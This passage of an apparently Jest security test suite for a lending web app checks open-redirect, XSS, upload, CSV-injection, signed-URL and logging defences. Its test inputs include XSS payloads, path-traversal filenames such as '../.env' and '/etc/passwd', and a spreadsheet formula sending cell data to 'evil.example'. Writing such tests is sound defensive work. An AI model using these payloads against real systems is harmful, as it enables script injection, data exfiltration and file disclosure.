        const r = await request(srv()).get(`/r/${code}?to=https://evil.example`).redirects(0);
        if (r.status === 302) {
          expect(new URL(r.headers.location as string).origin).toBe(base);
          expect(r.headers.location).not.toMatch(/evil/);
        } else expect(r.status).toBe(404);
      }
    });

    it('landing paths, redirect targets and canonical paths cannot be protocol-relative or absolute URLs', async () => {
      const w = await f.world();
      const c = await f.campaign(w);
      const sa = await f.staff(['super_admin']);
      for (const path of [
        '//evil.example',
        '//evil.example/x',
        'https://evil.example',
        '/\\evil.example',
        '/a b',
      ])
        await api('post', `/admin/campaigns/${c.id}/landing-pages`, sa.token, {
          path,
          label: 'Bad landing',
        }).expect(400);
      await api('post', `/admin/campaigns/${c.id}/landing-pages`, sa.token, {
        path: '/good-landing',
        label: 'Good landing',
      }).expect(201);
      for (const toPath of [
        '//evil.example',
        'https://evil.example',
        '/ok//evil.example',
        '/x/../../y',
      ])
        await api('post', '/admin/redirects', sa.token, { fromPath: '/old-page', toPath }).expect(
          400,
        );
      expect(await prisma.redirect.count()).toBe(0);
      const page = (extra: object) => ({
        type: 'ARTICLE',
        slug: `p-${Math.random().toString(36).slice(2, 8)}`,
        title: 'Canonical test page',
        bodyMarkdown: 'hello',
        ...extra,
      });
      await api(
        'post',
        '/admin/content',
        sa.token,
        page({ canonicalPath: '//evil.example/x' }),
      ).expect(400);
      await api('post', '/admin/content', sa.token, page({ canonicalPath: '/fine-path' })).expect(
        201,
      );
      expect(
        (await api('get', '/redirects/resolve?path=//evil.example').expect(200)).body.data,
      ).toBeNull();
    });
  });

  // ═════════════════════ 8. CMS XSS ═════════════════════
  describe('CMS html', () => {
    it('script, event handlers and javascript:/data: links in markdown are neutralised in GET /content', async () => {
      const ed = await f.staff(['content_editor']);
      const mgr = await f.staff(['content_manager']);
      const pub = await f.staff(['content_manager']);
      const payload = [
        '# T',
        '<script>alert(1)</script>',
        '<img src=x onerror=alert(2)>',
        '[click](javascript:alert(3))',
        '[click](JaVaScRiPt:alert(4))',
        '[click](&#106;avascript:alert(5))',
        '[click](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)',
        '[click](vbscript:msgbox(1))',
        '![x](javascript:alert(6))',
        '![x](http://insecure.example/a.png)',
        '<a href="javascript:alert(7)" onclick="alert(8)">raw</a>',
        '<iframe src="https://evil.example"></iframe>',
        '<svg onload=alert(9)>',
        '<style>body{display:none}</style>',
        '[ok](https://example.test/page)',
      ].join('\n\n');
      const slug = `xss-${Math.random().toString(36).slice(2, 8)}`;
      const p = (
        await api('post', '/admin/content', ed.token, {
          type: 'ARTICLE',
          slug,
          title: 'XSS probe',
          bodyMarkdown: payload,
          metaTitle: 'XSS probe',
          metaDescription: 'probe',
        }).expect(201)
      ).body.data;
      await api('post', `/admin/content/${p.id}/submit`, ed.token).expect(200);
      await api('post', `/admin/content/${p.id}/review`, mgr.token, { verdict: 'APPROVED' }).expect(
        200,
      );
      await api('post', `/admin/content/${p.id}/publish`, pub.token, {}).expect(200);
      const r = await api('get', `/content/${slug}`).expect(200);
      const html = String(r.body.data.html);
      expect(html).toContain('href="https://example.test/page"'); // the safe link survives
      // only the safe link and the (empty-src) image remain as real markup
      const tags = html.match(/<[^>]+>/g) ?? [];
      for (const t of tags) {
        expect(t).not.toMatch(/^<\/?(script|iframe|svg|style|object|embed|form|input)/i);
        expect(t).not.toMatch(/\son[a-z]+\s*=/i);
        expect(t).not.toMatch(/(javascript|vbscript|data):/i);
        expect(t).not.toMatch(/src="http:/i);
        for (const m of t.matchAll(/href="([^"]*)"/g))
          expect(m[1]).toMatch(/^(https:|mailto:|tel:)/);
        if (/^<a /i.test(t)) expect(t).toContain('rel="noopener noreferrer nofollow"');
      }
    });
  });

  // ═════════════════════ 9. file uploads, CSV, signed URLs ═════════════════════
  describe('file upload validation and signed URLs', () => {
    it('customer documents: content sniffing, size cap, malware, double extensions and traversal names', async () => {
      const w = await f.world();
      const { cust, application } = await customerWithApplication(w);
      const url = `/api/v1/me/applications/${application.publicId}/documents/pan`;
      const up = (buf: Buffer, filename: string) =>
        request(srv()).post(url).set(auth(cust.token)).attach('file', buf, { filename });
      await up(Buffer.from('MZ\x90\x00 evil'), 'pan.pdf').expect(400);
      await up(Buffer.from('<html><script>alert(1)</script></html>'), 'pan.png').expect(400);
      await up(Buffer.from('GIF89a....'), 'pan.jpg').expect(400);
      await up(
        Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>'),
        'pan.png',
      ).expect(400);
      await up(Buffer.alloc(0), 'empty.pdf').expect(400);
      await up(Buffer.concat([pdf, Buffer.alloc(5 * 1024 * 1024 + 10)]), 'big.pdf').expect(413);
      await up(
        Buffer.concat([pdf, Buffer.from('EICAR-STANDARD-ANTIVIRUS-TEST-FILE')]),
        'pan.pdf',
      ).expect(400);
      expect(
        (await prisma.applicationDocument.findFirstOrThrow({ where: { docType: 'pan' } })).status,
      ).toBe('INFECTED');
      for (const name of [
        'pan.pdf.exe',
        '../../../etc/passwd.pdf',
        '..\\..\\win.ini.pdf',
        'a'.repeat(300) + '.pdf',
      ]) {
        const r = await up(pdf, name);
        expect([name.slice(0, 20), r.status]).toEqual([name.slice(0, 20), 201]);
        const doc = await prisma.applicationDocument.findFirstOrThrow({
          where: { docType: 'pan' },
        });
        expect(doc.filename).toMatch(/^[\w.\- ]{1,120}$/);
        expect(doc.mime).toBe('application/pdf'); // from content, never from the name or the client
        expect(doc.storageKey).toMatch(/^apps\/[0-9a-f-]+\/[0-9a-f-]+-[0-9a-f]{16}$/);
      }
      await request(srv())
        .post(`/api/v1/me/applications/${application.publicId}/documents/..%2F..%2Fpan`)
        .set(auth(cust.token))
        .attach('file', pdf, { filename: 'x.pdf' })
        .expect(404);
    });

    it('media: only real PNG/JPEG/WebP; SVG, html-as-png and oversize are refused; served locked down', async () => {
      const sa = await f.staff(['super_admin']);
      const up = (buf: Buffer, filename: string, alt = 'An image') =>
        request(srv())
          .post('/api/v1/admin/media')
          .set(auth(sa.token))
          .field('altText', alt)
          .attach('file', buf, { filename });
      await up(
        Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'),
        'a.svg',
      ).expect(400);
      await up(Buffer.from('<html><script>alert(1)</script></html>'), 'a.png').expect(400);
      await up(Buffer.from('RIFF....AVI LIST'), 'a.webp').expect(400);
      await up(Buffer.alloc(2 * 1024 * 1024 + 100, 0x89), 'big.png').expect(413);
      const png = Buffer.concat([
        Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
        Buffer.from('<script>alert(1)</script>'),
      ]);
      await up(png, 'x.png', 'ab').expect(400); // alt text too short: accessibility rule
      const ok = await up(png, '../../evil.html.png').expect(201);
      const m = await prisma.mediaAsset.findFirstOrThrow();
      expect(m.filename).not.toMatch(/[\\/]/);
      expect(m.storageKey).toMatch(/^media\/[0-9a-f]{24}$/);
      const served = await request(srv()).get(ok.body.data.url).expect(200);
      expect(served.headers['content-type']).toBe('image/png');
      expect(served.headers['x-content-type-options']).toBe('nosniff');
      expect(served.headers['content-security-policy']).toMatch(/sandbox/);
    });

    it('imports: only .csv, no binary, 5 MB / 5000-row caps, traversal names are neutralised', async () => {
      const u = await f.staff(['data_steward']);
      const PH = 'legalName,displayName,type,contactEmail,contactPhone,coverage,internalNotes\n';
      const up = (buf: Buffer | string, filename: string) =>
        request(srv())
          .post('/api/v1/admin/imports')
          .set(auth(u.token))
          .field('kind', 'PARTNERS')
          .attach('file', Buffer.isBuffer(buf) ? buf : Buffer.from(buf), { filename });
      await up(PH, 'data.csv.exe').expect(400);
      await up(PH, 'data.xlsx').expect(400);
      await up(PH, 'data.csv.html').expect(400);
      await up(Buffer.concat([Buffer.from(PH), Buffer.from([0, 1, 2])]), 'data.csv').expect(400);
      await up(Buffer.alloc(5 * 1024 * 1024 + 10, 97), 'big.csv').expect(413);
      const rows = Array.from({ length: 5001 }, (_, i) => `Co ${i} Ltd,Co${i},LENDER,,,,`).join(
        '\n',
      );
      const job = (await up(PH + rows, 'many.csv').expect(201)).body.data;
      await f.drain();
      const j = (await api('get', `/admin/imports/${job.id}`, u.token).expect(200)).body.data;
      expect(j.status).toBe('FAILED');
      expect(j.error).toMatch(/Too many rows/);
      const t = (await up(PH + 'Alpha Ltd,Alpha,LENDER,,,,', '../../../tmp/x.csv').expect(201)).body
        .data;
      const row = await prisma.importJob.findUniqueOrThrow({ where: { id: t.id } });
      expect(row.filename).not.toMatch(/[\\/]/);
      expect(row.storageKey).toMatch(/^imports\/[0-9a-f]{16}$/);
    }, 60_000);

    it('CSV exports neutralise spreadsheet formulas', async () => {
      const w = await f.world();
      const sa = await f.staff(['super_admin']);
      const ref = (
        await api('post', '/leads', undefined, {
          productSlug: w.product.slug,
          name: 'Formula Test',
          phone: newPhone(),
          consents: [{ purpose: 'LEAD_SUBMISSION', version: 1, granted: true }],
        }).expect(202)
      ).body.data.reference as string;
      await prisma.lead.update({
        where: { publicId: ref },
        data: {
          name: `=HYPERLINK("http://evil.example/?x="&A1,"click")`,
          city: '@SUM(1+1)*cmd|calc!A0',
        },
      });
      const job = (
        await api('post', '/admin/exports', sa.token, {
          kind: 'LEADS',
          purpose: 'security audit formula check',
        }).expect(201)
      ).body.data;
      await f.drain();
      const url = (await api('get', `/admin/exports/${job.id}/download-url`, sa.token).expect(200))
        .body.data.url as string;
      const csv = (await request(srv()).get(new URL(url).pathname).expect(200)).text;
      expect(csv).toContain(`"'=HYPERLINK(`);
      expect(csv).toContain(`'@SUM(1+1)*cmd|calc!A0`);
      expect(csv).not.toMatch(/(^|,)=HYPERLINK/m);
      expect(csv).not.toMatch(/(^|,)"?@SUM/m);
    });

    it('signed file URLs: tampering, forged payloads, traversal keys and expiry are all refused', async () => {
      const w = await f.world();
      const { cust, application } = await customerWithApplication(w);
      await request(srv())
        .post(`/api/v1/me/applications/${application.publicId}/documents/pan`)
        .set(auth(cust.token))
        .attach('file', pdf, { filename: 'pan.pdf' })
        .expect(201);
      const doc = await prisma.applicationDocument.findFirstOrThrow({ where: { docType: 'pan' } });
      const sa = await f.staff(['super_admin']);
      const u = await api(
        'get',
        `/admin/applications/${application.id}/documents/${doc.id}/download-url`,
        sa.token,
      ).expect(200);
      const path = new URL(u.body.data.url).pathname;
      const ok = await request(srv()).get(path).expect(200);
      expect(ok.headers['content-disposition']).toMatch(/^attachment/);
      expect(ok.headers['x-content-type-options']).toBe('nosniff');
      expect(ok.headers['cache-control']).toMatch(/no-store/);

      const [body, sig] = path.split('/').pop()!.split('.') as [string, string];
      const claims = JSON.parse(Buffer.from(body, 'base64url').toString());
      const re = (c: object) => Buffer.from(JSON.stringify(c)).toString('base64url');
      const flip = sig.slice(0, -2) + (sig.endsWith('AA') ? 'BB' : 'AA');
      const bad = [
        `${body}.${flip}`,
        `${re({ ...claims, k: 'apps/other/secret' })}.${sig}`, // payload edited, old signature
        `${re({ ...claims, e: claims.e + 99999 })}.${sig}`, // expiry extended
        `${body}.`,
        `${body}`,
        `.${sig}`,
        'x.y',
      ];
      for (const t of bad) {
        const r = await request(srv()).get(`/api/v1/files/${t}`);
        expect([t.slice(0, 16), r.status]).toEqual([t.slice(0, 16), 404]);
      }
      // a correctly signed token for a key outside storage must still not read the disk
      const signer = app.get(SignedUrlService);
      for (const key of [
        '../../package.json',
        '../.env',
        '/etc/passwd',
        'apps/../../package.json',
      ]) {
        const t = new URL(signer.sign({ key, filename: 'x', mime: 'text/plain', actorId: 'a' }).url)
          .pathname;
        await request(srv()).get(t).expect(404);
      }
      // expiry: same genuine link, clock moved beyond FILE_URL_TTL_SECONDS
      const realNow = Date.now;
      Date.now = () => realNow() + 3_600_000;
      try {
        await request(srv()).get(path).expect(404);
      } finally {
        Date.now = realNow;
      }
      await request(srv()).get(path).expect(200);
    });
  });

  // ═════════════════════ 10. sensitive data in logs ═════════════════════
  describe('log hygiene', () => {
    it('a staff login + customer OTP login + lead + file link flow leaves no phone, email, OTP, password or token in the logs', async () => {
      const w = await f.world();
      const secretsSeen: string[] = [];
      const phone = newPhone();
      const email = `leak.probe.${Math.random().toString(36).slice(2, 8)}@example.test`;
      const sms = app.get(SimulatorSms);
      logBuf.length = 0;
      await request(srv()).post('/api/v1/customer/auth/otp/request').send({ phone }).expect(200);
      const code = /^(\d{6})/.exec(sms.outbox.at(-1)!.text)![1]!;
      const v = await request(srv())
        .post('/api/v1/customer/auth/otp/verify')
        .send({ phone, code, name: 'Leak Probe Person' })
        .expect(200);
      const refreshCookie = (v.headers['set-cookie'] as unknown as string[])[0]!;
      secretsSeen.push(
        phone,
        v.body.data.accessToken,
        /refresh_token=([^;]+)/.exec(refreshCookie)![1]!,
      );
      const leadPhone = newPhone();
      await request(srv())
        .post('/api/v1/leads')
        .send({
          productSlug: w.product.slug,
          name: 'Leak Probe Lead',
          phone: leadPhone,
          email,
          city: 'Pune',
          consents: consentsAll(),
        })
        .expect(202);
      secretsSeen.push(leadPhone, email);
      const staff = await makeStaff(prisma, ['super_admin']);
      const l = await request(srv())
        .post('/api/v1/auth/login')
        .send({ email: staff.email, password: PASSWORD })
        .expect(200);
      const en = await request(srv())
        .post('/api/v1/auth/mfa/enroll')
        .send({ mfaToken: l.body.mfaToken })
        .expect(200);
      const ver = await request(srv())
        .post('/api/v1/auth/mfa/verify')
        .send({ mfaToken: l.body.mfaToken, code: totp(en.body.secret as string) })
        .expect(200);
      secretsSeen.push(
        staff.email,
        PASSWORD,
        l.body.mfaToken,
        ver.body.accessToken,
        en.body.secret,
      );
      await request(srv())
        .post('/api/v1/auth/login')
        .send({ email: staff.email, password: 'Wrong-Password-1' })
        .expect(401);
      secretsSeen.push('Wrong-Password-1');
      await request(srv())
        .post('/api/v1/customer/auth/otp/verify')
        .send({ phone, code: '000001' })
        .expect(401);
      // a signed file link is a bearer credential: it must not be written to access logs either
      const { cust, application } = await customerWithApplication(w);
      await request(srv())
        .post(`/api/v1/me/applications/${application.publicId}/documents/pan`)
        .set(auth(cust.token))
        .attach('file', pdf, { filename: 'pan.pdf' })
        .expect(201);
      const doc = await prisma.applicationDocument.findFirstOrThrow({ where: { docType: 'pan' } });
      const sa = await f.staff(['super_admin']);
      const fu = await api(
        'get',
        `/admin/applications/${application.id}/documents/${doc.id}/download-url`,
        sa.token,
      ).expect(200);
      const filePath = new URL(fu.body.data.url).pathname;
      await request(srv()).get(filePath).expect(200);
      secretsSeen.push(filePath.split('/').pop()!);
      await new Promise((r) => setTimeout(r, 100));
      const logs = logBuf.join('');
      expect(logs.length).toBeGreaterThan(500); // the capture works and request logging is on
      expect(logs).toMatch(/"req":/);
      expect(secretsSeen.filter((s) => s && logs.includes(s))).toEqual([]);
      expect(logs).not.toMatch(new RegExp(`\\b${code}\\b`));
      expect(logs).not.toMatch(/Bearer [A-Za-z0-9_-]{20,}/);
      expect(logs).not.toMatch(/refresh_token=/);
    });
  });

  // ═════════════════════ 11. audit trail ═════════════════════
  describe('audit trail', () => {
    it('financial and administrative actions write audit rows and the hash chain verifies via the endpoint', async () => {
      const { a } = await fundedPublisher(true);
      const pay = (await api('post', '/portal/payouts', a.token).expect(201)).body.data;
      const sa = await f.staff(['super_admin']);
      await api('post', '/admin/roles', sa.token, {
        key: 'audit_probe',
        name: 'Probe',
        permissions: ['users:view'],
      }).expect(201);
      const actions = (await prisma.auditLog.findMany({ select: { action: true } })).map(
        (r) => r.action,
      );
      for (const required of [
        'commission_rule.created',
        'approval.approved',
        'commission.created',
        'payout_profile.changed',
        'payout_profile.verified',
        'payout.requested',
        'role.created',
        'auth.login',
      ])
        expect([required, actions.includes(required)]).toEqual([required, true]);
      const requested = await prisma.auditLog.findFirstOrThrow({
        where: { action: 'payout.requested' },
      });
      expect(requested.metadata).toMatchObject({ amountMinor: '60000' });
      expect(pay.id).toBeTruthy();

      const audit = await f.staff(['read_only_auditor']);
      const fin = await f.staff(['finance_manager']);
      const v = await api('get', '/admin/audit-logs/verify', audit.token).expect(200);
      expect(v.body).toMatchObject({ ok: true, brokenAtId: null });
      expect(v.body.checked).toBeGreaterThan(5);
      // non-auditors cannot read the log
      await api('get', '/admin/audit-logs', fin.token).expect(403);
      await api('get', '/admin/audit-logs/verify', fin.token).expect(403);
      // tampering is detected (superuser SQL; the application DB role has no UPDATE right in production)
      await prisma.$executeRawUnsafe('ALTER TABLE audit_logs DISABLE TRIGGER USER');
      try {
        await prisma.$executeRawUnsafe(
          `UPDATE audit_logs SET action = 'x.forged' WHERE id = (SELECT min(id) FROM audit_logs)`,
        );
        const t = await api('get', '/admin/audit-logs/verify', audit.token).expect(200);
        expect(t.body.ok).toBe(false);
        expect(t.body.brokenAtId).not.toBeNull();
      } finally {
        await prisma.$executeRawUnsafe('ALTER TABLE audit_logs ENABLE TRIGGER USER');
      }
    });

    it('privileged actions are attributed to the acting user with their client address', async () => {
      const s = await staffWith(['users:create']);
      await api('post', '/admin/users', s.token, {
        email: `a${Math.random().toString(36).slice(2, 7)}@example.test`,
        fullName: 'Audited Person',
        password: 'Another-Strong-Pass1',
        roleIds: [],
      }).expect(201);
      const row = await prisma.auditLog.findFirstOrThrow({ where: { action: 'user.created' } });
      expect(row.actorId).toBe(s.id);
      expect(row.ip).toBeTruthy();
    });
  });
});
